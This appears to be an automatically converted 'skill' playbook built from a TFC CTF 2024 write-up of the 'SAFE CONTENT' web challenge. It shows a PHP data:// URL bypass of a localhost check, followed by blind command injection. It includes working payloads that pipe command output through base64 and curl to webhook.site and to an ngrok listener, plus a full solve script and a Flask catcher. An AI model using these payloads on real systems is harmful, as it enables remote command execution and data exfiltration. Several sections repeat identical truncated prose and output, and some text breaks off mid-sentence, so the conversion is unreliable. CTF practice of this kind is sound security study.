---
id: challenge-safe-content-de10a5
name: SAFE CONTENT
description: Solved by: @siunam 87 solves / 100 points Author: @skyv3il Difficulty: Medium Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆
category: web
triggers: [safe content, file_upload, tfc ctf 2024, safe, content]
tools: [curl, python, file, wireshark, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-673355241fca
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# SAFE CONTENT

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-673355241fca.json` (`TECH-AFABC288F991EB76`)
**Source validation:** `imported`

## When to use

- SAFE CONTENT
- file_upload
- TFC CTF 2024

## Steps

### 1. Enumeration

Index page: In here, we can submit a URL and the web application responses back the URL's content to us. Let's try it! Hmm... Nothing happened. When we clicked the "Fetch Content" button, it'll send a GET request to / with parameter url. There's not much we can do in here. In this challenge, we can go to /src.php to view the source code of this challenge: Let's read the source code and see what we can find. After reviewing this web application source code, we have the following findings: 1. This

**Expected:** function isAllowedIP($url, $allowedHost) { $parsedUrl = parse_url($url); if (!$parsedUrl || !isset($parsedUrl['host'])) { return false; } return $parsedUrl['host'] === $allowedHost; } [...] if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['url'])) { $url = $_GET['url']; $allowedIP = 'localhost'; if (isAllowedIP($url, $allowedIP)) { [...] } } ... function fetchContent($url) { $context = stream_context_create([ 'http' => [ 'timeout' => 5 // Timeout in seconds ] ]); $content = @file_get_cont

### 2. Bypassing `localhost` Filter

First off, let's figure out how to bypass the localhost filter. In the PHP world, many weird things have been implemented. For instance, PHP wrappers. Based on my experience, if there's no sanitization in PHP function file_get_contents, we could abuse PHP wrappers to achieve attacks like arbitrary file reads, RCE (Remote Code Execution). If we take a look at the PHP wrapper documentation, you'll noticed that there's a wrapper called data://, which is defined in RFC 2397. The data URI scheme is a

**Expected:** data:image/jpeg;base64,/9j/4AAQSkZJRgABAgAAZABkAAD[...] ... ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:43:51(HKT)] └> php test.php [*] Payload: foobar [*] URL: data:text/plain,Zm9vYmFy [*] Parsed URL: array(2) { ["scheme"]=> string(4) "data" ["path"]=> string(19) "text/plain,Zm9vYmFy" } [*] Final content: foobar ... ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:54:05(HKT)] └> php test.php [*] Payload: foobar [*] URL: data:text@localhost/plain,

### 3. Bypassing `localhost` Filter (command 2)

First off, let's figure out how to bypass the localhost filter. In the PHP world, many weird things have been implemented. For instance, PHP wrappers. Based on my experience, if there's no sanitization in PHP function file_get_contents, we could abuse PHP wrappers to achieve attacks like arbitrary file reads, RCE (Remote Code Execution). If we take a look at the PHP wrapper documentation, you'll noticed that there's a wrapper called data://, which is defined in RFC 2397. The data URI scheme is a Documented artifact: //:@:/

**Expected:** data:image/jpeg;base64,/9j/4AAQSkZJRgABAgAAZABkAAD[...] ... ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:43:51(HKT)] └> php test.php [*] Payload: foobar [*] URL: data:text/plain,Zm9vYmFy [*] Parsed URL: array(2) { ["scheme"]=> string(4) "data" ["path"]=> string(19) "text/plain,Zm9vYmFy" } [*] Final content: foobar ... ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:54:05(HKT)] └> php test.php [*] Payload: foobar [*] URL: data:text@localhost/plain,

### 4. Bypassing `localhost` Filter (command 3)

First off, let's figure out how to bypass the localhost filter. In the PHP world, many weird things have been implemented. For instance, PHP wrappers. Based on my experience, if there's no sanitization in PHP function file_get_contents, we could abuse PHP wrappers to achieve attacks like arbitrary file reads, RCE (Remote Code Execution). If we take a look at the PHP wrapper documentation, you'll noticed that there's a wrapper called data://, which is defined in RFC 2397. The data URI scheme is a

```bash
$url = "data:text@localhost/plain,$base64EncodedPayload";
```

**Expected:** data:image/jpeg;base64,/9j/4AAQSkZJRgABAgAAZABkAAD[...] ... ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:43:51(HKT)] └> php test.php [*] Payload: foobar [*] URL: data:text/plain,Zm9vYmFy [*] Parsed URL: array(2) { ["scheme"]=> string(4) "data" ["path"]=> string(19) "text/plain,Zm9vYmFy" } [*] Final content: foobar ... ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:54:05(HKT)] └> php test.php [*] Payload: foobar [*] URL: data:text@localhost/plain,

### 5. Blind OS Command Injection

Now that we can bypass the localhost filter in the parsed URL, let's figure out how to exploit this blind OS command injection vulnerability! But before we test this, let's update our test script: Now, to exploit this OS command injection vulnerability, we'll need to: 1. Escape the echo command 2. Use && bitwise and operator to execute the next command 3. Comment out the rest of the intended command via # character Here's the payload: If we run the script, we shouldn't get any result: This is be

```bash
| base64 > /tmp/.tfc > /dev/null 2>&1
$command = 'echo ' . $content . ' | base64 > /tmp/' . date('YmdHis') . '.tfc > /dev/null 2>&1';
echo "[*] Executed OS command: $command\n";
exec($command);
?>
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:15:31(HKT)] └> php test.php [*] Payload: '' && id # [*] URL: data://text@localhost/plain,JycgJiYgaWQgIw== [*] Parsed URL: array(4) { ["scheme"]=> string(4) "data" ["host"]=> string(9) "localhost" ["user"]=> string(4) "text" ["path"]=> string(23) "/plain,JycgJiYgaWQgIw==" } [*] Final content: '' && id # [*] Executed OS command: echo '' && id # | base64 > /tmp/20240805071534.tfc > /dev/null 2>&1 ... ┌[siunam♥Mercury]-(~/ctf/TFC

### 6. Blind OS Command Injection (command 2)

Now that we can bypass the localhost filter in the parsed URL, let's figure out how to exploit this blind OS command injection vulnerability! But before we test this, let's update our test script: Now, to exploit this OS command injection vulnerability, we'll need to: 1. Escape the echo command 2. Use && bitwise and operator to execute the next command 3. Comment out the rest of the intended command via # character Here's the payload: If we run the script, we shouldn't get any result: This is be

```bash
$payload = "'' && id #";
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:15:31(HKT)] └> php test.php [*] Payload: '' && id # [*] URL: data://text@localhost/plain,JycgJiYgaWQgIw== [*] Parsed URL: array(4) { ["scheme"]=> string(4) "data" ["host"]=> string(9) "localhost" ["user"]=> string(4) "text" ["path"]=> string(23) "/plain,JycgJiYgaWQgIw==" } [*] Final content: '' && id # [*] Executed OS command: echo '' && id # | base64 > /tmp/20240805071534.tfc > /dev/null 2>&1 ... ┌[siunam♥Mercury]-(~/ctf/TFC

### 7. Blind OS Command Injection (command 3)

Now that we can bypass the localhost filter in the parsed URL, let's figure out how to exploit this blind OS command injection vulnerability! But before we test this, let's update our test script: Now, to exploit this OS command injection vulnerability, we'll need to: 1. Escape the echo command 2. Use && bitwise and operator to execute the next command 3. Comment out the rest of the intended command via # character Here's the payload: If we run the script, we shouldn't get any result: This is be

```bash
$payload = "'' && id | base64 | curl -d @- https://webhook.site/ #";
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:15:31(HKT)] └> php test.php [*] Payload: '' && id # [*] URL: data://text@localhost/plain,JycgJiYgaWQgIw== [*] Parsed URL: array(4) { ["scheme"]=> string(4) "data" ["host"]=> string(9) "localhost" ["user"]=> string(4) "text" ["path"]=> string(23) "/plain,JycgJiYgaWQgIw==" } [*] Final content: '' && id # [*] Executed OS command: echo '' && id # | base64 > /tmp/20240805071534.tfc > /dev/null 2>&1 ... ┌[siunam♥Mercury]-(~/ctf/TFC

### 8. Exploitation

Armed with the above information, we can write a solve script to get the flag! app.py, A Python Flask web application to catch incoming POST request: solve.py, A Python script to send our payload to the remote challenge instance: Run app.py to start our Flask web application Port forwarding our Flask web application Run the solve.py Result can be seen in our app.py log Let's get the flag! Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
from flask import Flask, request
from base64 import b64decode

app = Flask(__name__)

@app.route('/', methods=['POST'])
def index():
    formData = request.form

    result = str()
    for data in formData:
        paddedBase64EncodedResult = data + '=' * (-len(data) % 4)
        result += b64decode(paddedBase64EncodedResult).decode().strip()

    print(f'[+] We successfully received a POST body data:\n{result}')
    return ''

if __name__ == '__main__':
    app.run('0.0.0.0', port=80, debug=True)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:56:46(HKT)] └> python3 app.py * Serving Flask app 'app' * Debug mode: on WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead. * Running on all addresses (0.0.0.0) * Running on http://127.0.0.1:80 * Running on http://{target_ip}:80 [...] ... ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:56:26(HKT)] └> ngrok http 80 [...] Forwarding https

### 9. Exploitation (command 2)

Armed with the above information, we can write a solve script to get the flag! app.py, A Python Flask web application to catch incoming POST request: solve.py, A Python script to send our payload to the remote challenge instance: Run app.py to start our Flask web application Port forwarding our Flask web application Run the solve.py Result can be seen in our app.py log Let's get the flag! Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
from base64 import b64encode

def solve(attackerUrl, challengeBaseUrl, command):
    payload = f'"" && {command} | base64 | curl -d @- {attackerUrl} #'
    base64EncodedPayload = b64encode(payload.encode()).decode()
    url = f'data://text@localhost/plain,{base64EncodedPayload}'
    print(f'[*] Sending payload: {payload}')
    print(f'[*] Final URL: {url}')

    requests.get(f'{challengeBaseUrl}/', params={ 'url': url })

if __name__ == '__main__':
    attackerUrl = 'https://2322-{REDACTED}.ngrok-free.app/'
    challengeBaseUrl = 'http://challs.tfcctf.com:31936'

    try:
        while True:
            command = input('$ ')
            solve(attackerUrl, challengeBaseUrl, command)
    except KeyboardInterrupt:
        print('\n[*] Bye!')
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:56:46(HKT)] └> python3 app.py * Serving Flask app 'app' * Debug mode: on WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead. * Running on all addresses (0.0.0.0) * Running on http://127.0.0.1:80 * Running on http://{target_ip}:80 [...] ... ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:56:26(HKT)] └> ngrok http 80 [...] Forwarding https

### 10. Exploitation (command 3)

Armed with the above information, we can write a solve script to get the flag! app.py, A Python Flask web application to catch incoming POST request: solve.py, A Python script to send our payload to the remote challenge instance: Run app.py to start our Flask web application Port forwarding our Flask web application Run the solve.py Result can be seen in our app.py log Let's get the flag! Flag: <REDACTED_FLAG>

```bash
ls -lah /
[*] Sending payload: "" && ls -lah / | base64 | curl -d @- https://2322-{REDACTED}.ngrok-free.app/ #
[*] Final URL: data://text@localhost/plain,IiI[...]
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:56:46(HKT)] └> python3 app.py * Serving Flask app 'app' * Debug mode: on WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead. * Running on all addresses (0.0.0.0) * Running on http://127.0.0.1:80 * Running on http://{target_ip}:80 [...] ... ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:56:26(HKT)] └> ngrok http 80 [...] Forwarding https

## Placeholders to review

`POST`, `REDACTED`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
